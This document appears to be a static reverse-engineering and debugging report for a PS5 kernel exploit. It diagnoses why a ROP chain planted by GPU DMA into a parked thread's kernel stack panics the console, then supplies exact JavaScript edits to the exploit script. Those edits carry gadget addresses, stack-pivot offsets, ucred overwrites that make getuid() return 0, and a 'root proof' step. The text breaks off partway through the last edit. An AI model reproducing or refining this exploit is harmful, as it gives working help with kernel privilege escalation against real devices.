# ANGLE B — what faults at the wake (14.22 `kernel.elf`, .text == 14.00)

Static RE only. Unslid base `0xffffffff80210000`. All addresses unslid unless marked `+slide`.
Input state: `restores=12`, `WBUF-LANDED=YES`, `gate=CLEAN`, §6.1 TD-from-`[S+0x08]` applied,
`[S+0x68]`/`[S+0x70]` read as ZERO, console still panics (No Signal).

---

## VERDICT (one line)

**`[S+0x68] = [S+0x70] = 0` is the CORRECT pristine value for a `select()` park — cause (b) is
REFUTED, with six independent frame-identity constraints satisfied by the dumped frame.** The
panic is a **delivery** fault, not a design fault: *nothing in the current 3-batch build ever reads
the kstack page after the plant*, so neither the ENTRY nor the BODY landing has ever been observed
— and the one gate that exists (`WBUF-LANDED`) witnesses `WBUF[0]`, the single cell that is never
patched. Confidence: high on the refutation (proved from instructions), high on "delivery is
unwitnessed" (proved from the JS control flow).

---

## 1. Must a pristine `sleepq_catch_signals` frame have non-zero `[S+0x68]`/`[S+0x70]`?

### 1.1 Which register lands in which slot (byte-verified)

```
0xffffffff80e47180  55              push rbp      -> [S+0x78]
0xffffffff80e47181  4889e5          mov  rbp,rsp
0xffffffff80e47184  4157            push r15      -> [S+0x70]   <-- the "anomaly"
0xffffffff80e47186  4156            push r14      -> [S+0x68]   <-- the "anomaly"
0xffffffff80e47188  4155            push r13      -> [S+0x60]
0xffffffff80e4718a  4154            push r12      -> [S+0x58]
0xffffffff80e4718c  53              push rbx      -> [S+0x50]
0xffffffff80e4718d  4883ec18        sub  rsp,0x18 -> locals [S+0x38..0x48]
```

`sleepq_wait_sig` calls `sleepq_catch_signals` **immediately** after its own prologue:

```
0xffffffff80e47100  55              push rbp
0xffffffff80e47101  4889e5          mov  rbp,rsp
0xffffffff80e47104  4156            push r14
0xffffffff80e47106  53              push rbx
0xffffffff80e47107  e874000000      call 0xffffffff80e47180     ; <-- no r14/r15 write before the call
```

⇒ `[S+0x68]` and `[S+0x70]` are **`_cv_wait_sig`'s r14 and r15 verbatim**, as they stood at
`0x8094c69d call sleepq_wait_sig`.

### 1.2 `_cv_wait_sig`'s r14 at the call = **0** (DROP_GIANT recursion count)

Every write to r14 in `0x8094c500 … 0x8094c69d`:

```
0xffffffff8094c51c  4989f6      mov   r14, rsi          ; r14 = lock_object*   (transient)
0xffffffff8094c58b  4c8975c0    mov   [rbp-0x40], r14   ; lock saved to a LOCAL, r14 is now free
0xffffffff8094c5b1  4531f6      xor   r14d, r14d        ; r14 = 0   <-- DROP_GIANT count
0xffffffff8094c5d8  4531f6      xor   r14d, r14d        ; r14 = 0   (Giant-owned branch)
0xffffffff8094c600  41ffc6      inc   r14d              ; ONLY inside the Giant-unwind loop
0xffffffff8094c60c  488b5dc0    mov   rbx, [rbp-0x40]   ; lock reloaded from the local, not r14
```

The `inc r14d` loop at `0x8094c5e0…0x8094c60a` is entered only when
`(Giant.mtx_lock & ~7) == curthread` (`0x8094c5bc cmp rbx,r13` / `0x8094c5bf jnz 0x8094c60c`).
A `select()`-parked thread does **not** own Giant ⇒ the loop never runs ⇒ **r14 = 0 at the call.**

### 1.3 `_cv_wait_sig`'s r15 at the call = **0** (`lock_state` returned by `unlock_mtx`)

```
0xffffffff8094c570  4c8b3cc1    mov  r15, [rcx+rax*8]   ; r15 = LOCK_CLASS(lock)  (transient)
0xffffffff8094c5b4  4c897db0    mov  [rbp-0x50], r15    ; class saved to a LOCAL
0xffffffff8094c61c  4531ff      xor  r15d, r15d         ; r15 = lock_state = 0
0xffffffff8094c63a  4c8b65b0    mov  r12, [rbp-0x50]    ; class reloaded into r12
0xffffffff8094c652  4d8b7c2430  mov  r15, [r12+0x30]    ; r15 = class->lc_unlock
0xffffffff8094c673  41ffd7      call r15                ; lock_state = lc_unlock(lock)
0xffffffff8094c67c  4989c7      mov  r15, rax           ; r15 = lock_state
```

The lock for `seltdwait` is a **sleep mutex**. `lock_classes[]` @`0xffffffff827a8b30`:
entry `[1]` = `0xffffffff81d0a270`, `lc_flags = 0x09` = `LC_SLEEPLOCK|LC_RECURSABLE`
(= `lock_class_mtx_sleep`; entry `[0]` has `0x0a` = `LC_SPINLOCK|LC_RECURSABLE` = mtx_spin).
Its `lc_unlock` (`+0x30`) = `0xffffffff80474aa0`:

```
0xffffffff80474aa0  e9abad2500   jmp  0xffffffff806cf850        ; unlock_mtx thunk
0xffffffff806cf850  55           push rbp
0xffffffff806cf851  4889e5       mov  rbp,rsp
0xffffffff806cf854  4883c718     add  rdi,0x18
0xffffffff806cf858  e813060000   call 0xffffffff806cfe70        ; mtx_unlock
0xffffffff806cf85d  31c0         xor  eax,eax                   ; *** RETURNS 0 ***
0xffffffff806cf860  c3           ret
```

⇒ **`lock_state = 0` ⇒ r15 = 0 at the call.**
(`LC_SLEEPABLE` = `0x04` is clear in `lc_flags=0x09`, so the `test byte [r12+0x08],4` branch at
`0x8094c641`/`0x8094c676` is not taken — no extra `sleepq_lock`, no r15 reuse.)

### 1.4 Answer

> **NO. A pristine `select()` / `_cv_wait_sig` park MUST have `[S+0x68] = 0` and `[S+0x70] = 0`.**
> Non-zero values there would mean either Giant was held (r14 = recursion count) or the lock was
> **not** a plain sleep mutex (r15 = a non-zero `lock_state`, e.g. `unlock_sx` returning 1) — i.e.
> a *different* caller. The dumped zeros are the expected signature, not damage.

### 1.5 The dumped frame is provably genuine (six independent constraints)

Using today's dump (slide `0x498fc8f0`):

| constraint | why it must hold | observed |
|---|---|---|
| `[S] = 0x80e32b24+slide` | `0x80e32b1f call sched_switch` RA | ✔ (gate) |
| `[S+0x80] = 0x80e4710c+slide` | `0x80e47107 call scs` RA | ✔ (`ca7439fc`) |
| `[S+0x30] = 0x80e472c7+slide` | `0x80e472c2 call sleepq_switch` RA | ✔ (`ca743bb7`) |
| `[S+0x28] = S+0x78` | mi_switch's rbp == `rbp_scs` | ✔ |
| `[S+0x08] == [S+0x60]`, kernel ptr | `rbx=gs:[0]`@`0x80e4719b` vs `r13=gs:[0]`@`0x8094c511` — both `curthread` | ✔ both `ffffbfdd42d48d20` |
| `[S+0x20] == [S+0x58]` | `r15=rdi`@`0x80e47191` (wchan) vs `r12=rdi`@`0x8094c51f` (cvp); `0x8094c698 mov rdi,r12` ⇒ wchan **is** cvp. **Only `_cv_wait_sig` satisfies this** | ✔ both `ffffbfd95ba025c0` |

And a seventh, decisive cross-check — the **sleepq bucket hash**:

```
0xffffffff80e47194  lea   rcx, [0xffffffff8402c330]    ; sleepq_chains (14.22 VA)
0xffffffff80e471a4  mov   eax, r15d
0xffffffff80e471a7  shr   eax, 0x08
0xffffffff80e471aa  xor   eax, r15d
0xffffffff80e471ad  movzx eax, al                      ; idx = ((wchan>>8) ^ wchan) & 0xff
0xffffffff80e471b0  lea   rax, [rax+rax*4]             ; idx*5
0xffffffff80e471b4  lea   r14, [rcx+rax*8]             ; &sleepq_chains[idx]  (stride 40)
```
Observed `[S+0x18] = 0xffffffff84031e08`. With the measured 14.00 data-segment shift of **+0x3710**
(the same shift already proven for `__stack_chk_guard`: 14.22 `0x83b5c310` → 14.00 `0x83b5fa20`),
`sleepq_chains_14.00 = 0x8402c330 + 0x3710 = 0x8402fa40`, so
`(0x84031e08 − 0x8402fa40)/40 = 0x23c8/40 = 229` — an exact entry boundary.
And from the observed wchan `0xffffbfd95ba025c0`: `(0xc0 ^ 0x25) = 0xe5 = 229`. **Exact match.**

> **Cause (b) is REFUTED.** The reclaimed object is a byte-consistent, pristine
> `sys_select → seltdwait → _cv_wait_sig → sleepq_wait_sig → sleepq_catch_signals` park.
> The plant geometry derived from it (`S`, `C=S−0x400`, the 11-qword window) is correct.

---

## 2. Ranked panic causes

### #1 — **The plant is never observed: ENTRY/BODY delivery into the kstack is wholly unwitnessed** (cause (a), generalised) — HIGH

**Kernel-side evidence that this is lethal and silent.** If any per-fire magic survives into the
planted image:

* `C_MAGIC` surviving in `[S+0x38]` ⇒ `0x8049974a: 5c c3` `pop rsp` loads
  `rsp = 0xC0C0C0C0C0C0C0C0`, then `c3` faults on the load → **#PF with IF=0 while the spin
  thread-lock is held → immediate panic, no beacon, No Signal.**
* `SVA_M30_MAGIC` surviving ⇒ `pop rax` = `0x5A305A305A305A30`, then
  `0x8058ea87: 48 89 48 60` `mov [rax+0x60],rcx` → same instant panic.
* `BODY[0]` absent ⇒ the pivot's `ret` consumes stale kstack garbage at `C` → same.

**JS-side evidence that it is unwitnessed** (`dce_cap62.js`, current 3-batch build):

| claimed witness | what it actually reads | verdict |
|---|---|---|
| `poc_wbuf_verify` `WBUF[0]==G_POPRSP+slide` | `WBUF+0` = `ENTRY[0]`, **the one cell `restore_pairs` never patches** | blind to all 13 patched cells and to the whole BODY half of the copy |
| `poc_main` `HITGATE` `entryOK = bb(0x34e8)`, `bodyOK = bb(0x30b8)` | `DST`, written by **BATCH1's pre-plant** GPU read (`ioc`, `poc_run`) | structurally always "miss"; can never see a plant |
| `poc_main` `PLANTCHK` | guarded by `if (NOWAKE && DOFIRE)`, but `poc_run2`/`poc_run3` both start with `if (… || NOWAKE) return [];` ⇒ **with `NOWAKE=true` nothing is ever planted** | dead code; it has never witnessed a real plant |
| `WEAPON2 C_content(0x30b8…)` | `DST` again (pre-plant) | the all-zero reading quoted in the fire-state is expected and meaningless |

There is **no GPU read anywhere in the build after `iocW`/`iocW2`.** `DST` only ever holds the
pass-2 snapshot. So the fire-state line "ENTRY delivery is byte-perfect" is proving the *source
buffer*, not the destination.

Sub-causes folded in here, all equally unobserved and all producing the same instant panic:
1. one or more `st(WBUF+off, val)` patch writes not landing ⇒ raw magic planted;
2. `iocW2` (BODY) not executing or its IB malformed ⇒ pivot into stale stack garbage;
3. the page changing owner between the pass-2 gate read and the pass-4 plant ⇒ the page-relative
   DMA lands on a *different* frame while `C`/`S`/`SAVEDk` carry the stale absolute KVAs.

Note (a) cannot be "BODY missed, ENTRY landed" for a *physical* reason: `WOFF+0x30 = 0x34e8` and
`WOFF−0x400 = 0x30b8` are **in the same 4 KiB page (page 3)** of `P`, so they share one stale GPU
PTE. A BODY-only failure therefore requires a BODY-*specific* software defect (2 above) — which is
exactly what the read-back distinguishes.

### #2 — **The panic may not be at the wake at all: the plant submit itself** — MEDIUM-HIGH

Nothing in the evidence places the fault at the wake. `WBUF-LANDED` is beaconed **between pass 3
and pass 4**, i.e. before BATCH3 is even built. The entire BATCH3 ROP chain — `open(/dev/gc)`,
`iocW`, `iocW2`, `nanosleep`, `write(wake)`, dwell, `getuid`, `cap62_oracle`, `munmap` — runs with
no intermediate beacon. A GPU-VM write fault through the stale/attr-flipped PTE (`gc` driver
`gvmsw` path) would kill the console at `iocW`/`iocW2` and look identical.

*Free datum already in the operator's log:* `boot.js` emits `beacon_sync('TRIG_PRE','pass=4')`
before the pass-4 trigger and `TRIG_DONE` after. Presence of `TRIG_PRE pass=4` confirms the death
is inside pass-4 ROP; it still does not separate plant from wake — the §3 probe does.

### #3 — **ENTRY DMA write-size overrun (§6.2)** — LOW-MEDIUM

Mechanism is sound and fatal: a rounded-up ENTRY write from `WBUF` (whose `0x10…0xFF` is zero,
because `COPY_SCRATCH` was `malloc`-zeroed and the BODY starts at `+0x100`) deposits zeros upward
from `[S+0x40]`. The BODY's 11-qword restore repairs `[S+0x30 … S+0x80]`, so the first *unrepaired*
casualty is `[S+0x88]` at +0x58 and the first unrecoverable is `[S+0xA0]` at +0x70:

```
0xffffffff80e4716c  5b     pop rbx  <- [S+0x88]
0xffffffff80e4716d  415e   pop r14  <- [S+0x90]
0xffffffff80e4716f  5d     pop rbp  <- [S+0x98]
0xffffffff80e47170  c3     ret      <- [S+0xA0]     ; = 0 ⇒ jump to NULL ⇒ panic AFTER the body ran
```

A priori low: the PM4 `DMA_DATA` byte_count field is byte-granular and the identical packet shape
reads `0x40000` bytes correctly today. Ranked below #1/#2 only on prior, not on consequence — and
the §3 probe measures it exactly, for free.

### #4 — **Epilogue / ucred resume fault** — LOW (largely refuted)

Everything the body touches is now byte-verified against `kernel.elf`:

| claim | proof |
|---|---|
| `td_ucred` at `td+0x140` | `sys_getuid` @`0xffffffff804b0cb0`: `488b87400100` `mov rax,[rdi+0x140]` |
| `cr_ruid` at `ucred+0x08` | same function: `8b4008` `mov eax,[rax+0x08]`, then `488987080400` `mov [rdi+0x408],rax` (`td_retval`) |
| zeroing `*(ucred+0x04)` as a qword kills `cr_uid`(+0x04) **and** `cr_ruid`(+0x08) ⇒ `getuid()==0` | follows from the two above |
| `G_LEARAX` `0x80459440` | `48 8d 44 24 08 f3 c3` `lea rax,[rsp+8]; rep ret` |
| `G_POPRSP` `0x8049974a` | `5c c3` |
| `G_POPRAX` `0x80498da9` | `58 c3` |
| `GST` `0x8058ea87` | `48 89 48 60 c3` `mov [rax+0x60],rcx` |
| `GOR` `0x80a19154` | `48 09 08 c3` `or [rax],rcx` |
| §6.1 TD arithmetic | `G_LEARAX` ⇒ `rax = C+0x10 = S−0x3f0`; `+0x3f8 = S+0x08` ✔ (old `0x450` ⇒ `S+0x60`) |
| resume replay | `0x80e32b24 … 0x80e32b52` re-pops `[S+0x08..0x28]` and `ret`s through the restored `[S+0x30]` into `0x80e472c7 → jmp 0x80e473bd` → `add rsp,0x18; pop rbx/r12/r13/r14/r15/rbp; ret <- [S+0x80]` ✔ |

Residual, unverifiable statically: the PS5-specific `ucred+0x58` (authid) / `ucred+0x60` (caps)
field semantics — but neither write can fault (same allocation as the proven `+0x04/+0x08`), so
neither explains an *instant* panic.

One previously unlisted branch, benign: `0x80e32b30 jz 0x80e32b4a` — if PCPU `deadthread`
(`gs:0x18`) is non-NULL the tail pops the five registers and `0x80e32b45 jmp 0xffffffff80dbbb40`
(thread_stash) **tail-jumps**, so `[S+0x30]` becomes thread_stash's return address. With the
restore in place that is still `0x80e472c7+slide` ⇒ correct either way.

### #5 — **Non-pristine reclaimed frame** — REFUTED (see §1)

---

## 3. The single most decisive NOWAKE-safe diagnostic

### 3.1 Design: **plant to DEAD stack + read back + diff — nothing is ever armed**

Do not write `[S+0x30]`. Write the *same two images, through the same engine, into the same page*,
at addresses the wake-return path provably never reads, then GPU-read the page back and diff it
against BATCH1's pre-plant image of the same page.

| what | page-3 offset | KVA | live? |
|---|---|---|---|
| BODY image (unchanged target) | `0x0b8 … 0x3a7` | `C … C+0x2EF` = `S−0x400 … S−0x111` | dead: deepest live/scratch use is `S−0x68` = offset `0x450` |
| 2-qword guard gap | `0x3a8 … 0x3b7` | `S−0x110 … S−0x101` | dead — separates the two writes so an overrun is attributable |
| **ENTRY image at a harmless address** | `0x3b8 … 0x3c7` | `S−0x100 … S−0xF1` | dead |
| untouched | `0x4b8` = `S`, `0x4e8` = `[S+0x30]` | — | **never written ⇒ the frame is never armed ⇒ zero panic risk, no repair needed** |

Because the parked thread writes nothing while parked, **every qword of page 3 that differs between
the pre-plant image (`DST[0x3000..0x4000]`) and the post-plant read-back is a byte our DMA wrote.**
That diff *is* the measured blast radius.

This one fire discriminates all of the top causes:

| observation | conclusion |
|---|---|
| console survives and beacons at all | **#2 refuted**: the plant submit path is safe; the panic is at/after the pivot |
| run `0x0b8-0x3a0` present and `BODY[0]@0x0b8 == G_LEARAX+slide` | BODY DMA delivery works |
| run `0x0b8-0x3a0` missing/short | **#1 confirmed** (sub-cause 2): `iocW2` doesn't deliver |
| `ENTRY[1]@0x3c0 == C` (not `0xC0C0…`), `BODY[93]@0x3a0 == S` (not `0x5A5A…`) | the `st(WBUF+off)` patches land |
| any magic (`C0C0…`, `5A5A…`, `5A30…`, `5AED…`) in the read-back | **#1 confirmed** (sub-cause 1) — and it is *the* panic |
| a run extends past `0x3c7` (ENTRY probe) or past `0x3a7` into the gap | **#3 confirmed**, with the exact overrun length |
| `readback[0x4b8] != 0x80e32b24+slide` | **#1 confirmed** (sub-cause 3): the page changed owner between pass 2 and pass 4 |
| everything above clean | all of #1/#2/#3 are out ⇒ the fault is in-execution at the pivot/body/resume ⇒ next step is a minimal-body bisect (§3.4) |

### 3.2 Exact edits

All quoted OLD lines are verbatim from `galberik-userland/document/en/ps5/src/poc/dce_cap62.js`.

---

**EDIT 1 — probe flag.** OLD (line 37):

```js
const NOWAKE = false;      // (dry-run via FORCELEAK leak-only measure instead: NOWAKE still PLANTS a stale ROP into a live frame => teardown-wake panic)
```

NEW (replace that one line with two):

```js
const NOWAKE = false;      // (dry-run via FORCELEAK leak-only measure instead: NOWAKE still PLANTS a stale ROP into a live frame => teardown-wake panic)
const PLANTPROBE = true;   // WakeFaultRank §3: plant BODY to C + ENTRY image to the DEAD slot S-0x100, GPU-read page 3 back, diff vs the pre-plant image. [S+0x30] is NEVER written => the frame is never armed => NO wake, NO panic risk. Set false for a real fire.
```

---

**EDIT 2 — new GPU buffers.** OLD (line 69):

```js
const CMDW2 = 0x600800000n;  // separate IB/packet buffer for the C-body DMA-write submit
```

NEW (replace with four lines):

```js
const CMDW2 = 0x600800000n;  // separate IB/packet buffer for the C-body DMA-write submit
const CMDWG = 0x600700000n;  // PLANTPROBE: IB for the ENTRY-image DMA-write to the DEAD slot (page3 +0x3b8 = S-0x100)
const CMDR2 = 0x600900000n;  // PLANTPROBE: IB for the POST-PLANT GPU read-back submit (P page3 -> DSTB)
const DSTB  = 0x600c00000n;  // PLANTPROBE: POST-PLANT read-back destination (one page: P+0x3000 .. P+0x4000)
```

---

**EDIT 3 — map them.** OLD (lines 137-139, inside `poc_run`):

```js
    c.push(sc(SYSCALL.mmap, [WBUF, 0x4000, PROT_RW | GPU_R, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
```

NEW:

```js
    c.push(sc(SYSCALL.mmap, [WBUF, 0x4000, PROT_RW | GPU_R, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    if (PLANTPROBE) {
      c.push(sc(SYSCALL.mmap, [CMDWG, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
      c.push(sc(SYSCALL.mmap, [CMDR2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
      c.push(sc(SYSCALL.mmap, [DSTB, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    }
```

---

**EDIT 4 — close the WBUF-image blind spot (free, zero-risk, keep it permanently).**
OLD (`poc_wbuf_verify`, whole function body between the braces):

```js
  WBUF_LANDED = false;
  if (!TERMTEST || !DOFIRE || NOWAKE) return;
  const wb0 = (BigInt(u32(read32(Number(WBUF) + 4))) << 32n) | BigInt(u32(read32(Number(WBUF))));
  const rxlen = u32(read32(Number(COPYLEN)));
  const wantE0 = (G_POPRSP + SLIDE) & 0xffffffffffffffffn;
  WBUF_LANDED = (rxlen === 0x500 && wb0 === wantE0);
  beacon_sync('FIRE', 'WBUF-LANDED=' + (WBUF_LANDED ? 'YES' : 'NO') + ' recvlen=0x' + rxlen.toString(16) + '(want 0x500) WBUF[0]=0x' + wb0.toString(16) + '(want 0x' + wantE0.toString(16) + ')'); flush_beacons();
```

NEW:

```js
  WBUF_LANDED = false;
  if (!TERMTEST || !DOFIRE || NOWAKE) return;
  const wr64 = (o) => (BigInt(u32(read32(Number(WBUF) + o + 4))) << 32n) | BigInt(u32(read32(Number(WBUF) + o)));
  const wb0 = wr64(0);
  const rxlen = u32(read32(Number(COPYLEN)));
  const wantE0 = (G_POPRSP + SLIDE) & 0xffffffffffffffffn;
  const wantB0 = (BODY0 + SLIDE) & 0xffffffffffffffffn;
  // MAGIC-RESIDUE GATE (WakeFaultRank #1): WBUF[0] is the ONE cell restore_pairs never patches, so the old
  // gate was blind to all 13 patched cells. A surviving magic plants 0xC0C0.../0x5A5A... into the kstack =>
  // `pop rsp` / `mov [rax+0x60],rcx` on a garbage pointer with IF=0 => instant panic, no beacon. Scan the whole
  // 0x500 image: ANY residue => no plant, no wake.
  let magics = 0, firstMagicOff = -1;
  for (let o = 0; o < 0x500; o += 8) {
    const v = wr64(o);
    if (v === C_MAGIC || v === SVA_MAGIC || v === SVA_M30_MAGIC || (v & 0xffffffffffffff00n) === SAVED_BASE) {
      magics++; if (firstMagicOff < 0) firstMagicOff = o;
    }
  }
  const b0 = wr64(0x100);
  WBUF_LANDED = (rxlen === 0x500 && wb0 === wantE0 && b0 === wantB0 && magics === 0);
  beacon_sync('FIRE', 'WBUF-LANDED=' + (WBUF_LANDED ? 'YES' : 'NO') + ' recvlen=0x' + rxlen.toString(16) + '(want 0x500)'
    + ' WBUF[0]=0x' + wb0.toString(16) + '(want 0x' + wantE0.toString(16) + ')'
    + ' BODY[0]@0x100=0x' + b0.toString(16) + '(want 0x' + wantB0.toString(16) + ')'
    + ' ENTRY[1]@0x8=0x' + wr64(0x8).toString(16)
    + ' magic_residue=' + magics + (magics ? ' FIRST@0x' + firstMagicOff.toString(16) + ' => PATCHES DID NOT LAND, ABORT' : '')); flush_beacons();
```

---

**EDIT 5 — BATCH3: plant to dead stack, read back, never wake.**
OLD (`poc_run3`, lines 524-543):

```js
  const argW = mkib(CMDW), argW2 = mkib(CMDW2);
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
  c.push(iocW);                                             // plant ENTRY -> [S+0x30]
  c.push(iocW2);                                            // plant BODY  -> [C]
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 100000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // GPU-settle: DMA-write lands on the parked kstack BEFORE the wake
  c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));          // bare pipe wake — thread now wakes on the PLANTED frame
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
  c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x818n] }));  // cap62 oracle (22=ran)
  c.push(sc(SYSCALL.munmap, [P, SZ]));                        // FIX A: kill the stale userland GPU PTE for P post-reclaim
  return c;
```

NEW:

```js
  const argW = mkib(CMDW), argW2 = mkib(CMDW2);
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
  if (PLANTPROBE) {
    // === WakeFaultRank §3 PROBE: measure the plant, arm NOTHING ===
    // [S+0x30] (page3 +0x4e8) is NEVER written, so the parked frame stays pristine and the thread can wake at
    // any time (teardown included) with zero risk. The BODY goes to its real target C (dead stack, S-0x400) and
    // the ENTRY IMAGE goes to the dead slot S-0x100 (page3 +0x3b8), 2 qwords past the BODY end (+0x3a8) so an
    // overrun is attributable. Then GPU-read page 3 back into DSTB; poc_main diffs it against DST[0x3000..].
    const headerP = BigInt(pm4_type3_header(0x50, 6)), dmahP = BigInt(dma_data_header());
    const argWG = mkib(CMDWG), argR2 = mkib(CMDR2);
    const iocWG = sc(SYSCALL.ioctl, [0, 0xc0108102, argWG]);
    const iocR2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argR2]);
    c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW2, arg: 0 }, { to: iocWG, arg: 0 }, { to: iocR2, arg: 0 }] }));
    // write A: the real BODY plant -> [C] = [S-0x400] (identical to the live fire)
    c.push(iocW2);
    // write B: the ENTRY image (WBUF+0, incl. the patched C cell) -> dead slot S-0x100 = P + WOFF - 0x100
    c.push(st(CMDWG + 0x00n, (dmahP << 32n) | headerP));
    c.push(st(CMDWG + 0x08n, WBUF));
    c.push(st(CMDWG + 0x10n, P + WOFF - 0x100n));
    c.push(st(CMDWG + 0x18n, 0x10n));
    c.push(iocWG);
    c.push(st(TSBUF + 0x00n, 0n));
    c.push(st(TSBUF + 0x08n, 100000000n));
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                // GPU-settle before the read-back
    // read-back: P page3 -> DSTB (one page covers C@0x0b8, the probe@0x3b8, S@0x4b8, [S+0xA0]@0x558)
    c.push(st(CMDR2 + 0x00n, (dmahP << 32n) | headerP));
    c.push(st(CMDR2 + 0x08n, P + 0x3000n));
    c.push(st(CMDR2 + 0x10n, DSTB));
    c.push(st(CMDR2 + 0x18n, 0x1000n));
    c.push(iocR2);
    c.push(st(TSBUF + 0x00n, 0n));
    c.push(st(TSBUF + 0x08n, 100000000n));
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
    c.push(sc(SYSCALL.munmap, [P, SZ]));                      // NO WAKE, NO getuid/cap62 (nothing ran)
    return c;
  }
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
  c.push(iocW);                                             // plant ENTRY -> [S+0x30]
  c.push(iocW2);                                            // plant BODY  -> [C]
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 100000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // GPU-settle: DMA-write lands on the parked kstack BEFORE the wake
  c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));          // bare pipe wake — thread now wakes on the PLANTED frame
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
  c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x818n] }));  // cap62 oracle (22=ran)
  c.push(sc(SYSCALL.munmap, [P, SZ]));                        // FIX A: kill the stale userland GPU PTE for P post-reclaim
  return c;
```

---

**EDIT 6 — read the probe out.** `poc_main` runs *after* the pass loop (boot.js), i.e. after
BATCH3, so it is the right place. OLD (lines 640-648):

```js
    if (NOWAKE && DOFIRE) {
      // PLANT VERIFY (NOWAKE dry-run, DOFIRE only; a leak plants nothing): read back BODY[0]@[C] (DST 0x30b8).
      // BODY[0] must = G_LEARAX+slide if the GPU-DMA CMDW2 plant to [C] landed. MISS => the pivot would ret into garbage.
      const want = ((BODY0 + SLIDE) & 0xffffffffffffffffn).toString(16);
      const qp = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      const e0 = qp(0x34e8), b0 = qp(0x30b8), b1 = qp(0x30c0), b2 = qp(0x30c8);
      const bOK = b0 === want;
      beacon('PLANTCHK', 'ENTRY[0]@S+0x30=' + e0 + ' | BODY[0]@C=' + b0 + ' BODY[1]@C+8=' + b1 + ' BODY[2]@C+0x10=' + b2 + ' | want(G_LEARAX+slide)=' + want + ' => BODY_' + (bOK ? 'LANDED (CMDW2 GPU-write reliable)' : 'MISS (CMDW2 plant failed => pivot rets into garbage = the crash)')); flush_beacons();
    }
```

NEW:

```js
    if (PLANTPROBE && DOFIRE) {
      // WakeFaultRank §3 READ-OUT. DSTB = P page3 AFTER the probe plant; DST[0x3000..0x4000] = the BATCH1
      // PRE-plant image of the SAME page. A parked thread writes nothing, so every differing qword was written
      // by our DMA: the diff IS the measured blast radius. Nothing was planted at [S+0x30] => frame never armed.
      const db = Number(DSTB);
      const qb = (o) => { const lo = u32(read32(db + o)); const hi = u32(read32(db + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      const qa = (o) => { const lo = u32(read32(d + 0x3000 + o)); const hi = u32(read32(d + 0x3000 + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      const Sva2 = (BigInt('0x' + qb(0x4e0)) - 0x78n) & 0xffffffffffffffffn;   // rbp is untouched by the probe
      const Cva2 = (Sva2 - 0x400n) & 0xffffffffffffffffn;
      const wS   = ((0xffffffff80e32b24n + SLIDE) & 0xffffffffffffffffn).toString(16);
      const wE0  = ((G_POPRSP + SLIDE) & 0xffffffffffffffffn).toString(16);
      const wB0  = ((BODY0 + SLIDE) & 0xffffffffffffffffn).toString(16);
      let runs = [], start = -1, prev = -1, nd = 0;
      for (let o = 0; o < 0x1000; o += 8) {
        if (qb(o) !== qa(o)) { nd++; if (start < 0) start = o; prev = o; }
        else if (start >= 0) { runs.push('0x' + start.toString(16) + '-0x' + prev.toString(16)); start = -1; }
      }
      if (start >= 0) runs.push('0x' + start.toString(16) + '-0x' + prev.toString(16));
